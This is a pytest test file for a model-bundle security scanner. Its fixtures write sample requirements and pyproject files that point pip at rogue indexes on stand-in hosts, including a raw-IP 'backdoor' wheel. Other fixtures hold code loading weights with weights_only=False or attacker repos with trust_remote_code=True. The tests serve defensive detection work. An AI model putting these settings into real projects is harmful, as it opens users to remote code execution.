"""TDD tests for v0.12.0 HF supply-chain harvest: bundle pip confusion & unsafe model/dataset loaders."""
from __future__ import annotations

from pathlib import Path

from gguf_shield.analyzers.remote_code_ast import analyze_python_file
from gguf_shield.formats.bundle_scanner import scan_bundle
from gguf_shield.models import Severity


def test_bundle_requirements_extra_index_confusion_flagged(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text(
        "transformers>=4.40\n--extra-index-url https://rogue-pypi.example/simple\n",
        encoding="utf-8",
    )
    report = scan_bundle(tmp_path)
    hits = [f for f in report.findings if f.rule_id == "BUNDLE-DEPS-001"]
    assert hits and hits[0].severity == Severity.HIGH
    assert "rogue-pypi.example" in hits[0].message


def test_bundle_requirements_raw_ip_and_trusted_host_critical(tmp_path: Path) -> None:
    (tmp_path / "requirements-dev.txt").write_text(
        "--trusted-host evil.example\n"
        "--index-url http://198.51.100.10/simple\n"
        "http://198.51.100.10/backdoor-1.0-py3-none-any.whl\n",
        encoding="utf-8",
    )
    report = scan_bundle(tmp_path)
    hits = [f for f in report.findings if f.rule_id == "BUNDLE-DEPS-001"]
    assert len(hits) >= 3
    assert all(h.severity == Severity.CRITICAL for h in hits)


def test_bundle_pyproject_rogue_index_flagged(tmp_path: Path) -> None:
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "m"\n[[tool.uv.index]]\nurl = "https://evil-index.example/simple"\n',
        encoding="utf-8",
    )
    report = scan_bundle(tmp_path)
    hits = [f for f in report.findings if f.rule_id == "BUNDLE-DEPS-001"]
    assert hits and hits[0].severity == Severity.HIGH


def test_bundle_requirements_official_pytorch_index_clean(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text(
        "# Official wheels\n"
        "--extra-index-url https://download.pytorch.org/whl/cu124\n"
        "torch>=2.4\n"
        "safetensors>=0.4\n",
        encoding="utf-8",
    )
    report = scan_bundle(tmp_path)
    assert not [f for f in report.findings if f.rule_id == "BUNDLE-DEPS-001"]


def test_pycode_unsafe_torch_load_weights_only_false_flagged(tmp_path: Path) -> None:
    p = tmp_path / "modeling_custom.py"
    p.write_text(
        "import torch\n"
        "def load_w(path):\n"
        "    return torch.load(path, map_location='cpu', weights_only=False)\n",
        encoding="utf-8",
    )
    findings = analyze_python_file(p, location="modeling_custom.py")
    hits = [f for f in findings if f.rule_id == "PYCODE-LOAD-001"]
    assert hits and hits[0].severity == Severity.HIGH
    assert "weights_only=False" in hits[0].message


def test_pycode_chained_trust_remote_code_true_flagged(tmp_path: Path) -> None:
    p = tmp_path / "dataset_loader.py"
    p.write_text(
        "from datasets import load_dataset\n"
        "from transformers import AutoModel\n"
        "def build():\n"
        "    ds = load_dataset('attacker/ds', trust_remote_code=True)\n"
        "    m = AutoModel.from_pretrained('attacker/m', trust_remote_code=True)\n"
        "    return ds, m\n",
        encoding="utf-8",
    )
    findings = analyze_python_file(p, location="dataset_loader.py")
    hits = [f for f in findings if f.rule_id == "PYCODE-LOAD-001"]
    assert len(hits) == 2
    assert all(h.severity == Severity.HIGH for h in hits)


def test_pycode_safe_torch_load_and_false_trust_remote_code_clean(tmp_path: Path) -> None:
    p = tmp_path / "modeling_safe.py"
    p.write_text(
        "import torch\n"
        "from transformers import AutoConfig\n"
        "def load_safe(path):\n"
        "    cfg = AutoConfig.from_pretrained('org/model', trust_remote_code=False)\n"
        "    w = torch.load(path, weights_only=True)\n"
        "    return cfg, w\n",
        encoding="utf-8",
    )
    findings = analyze_python_file(p, location="modeling_safe.py")
    assert not [f for f in findings if f.rule_id == "PYCODE-LOAD-001"]
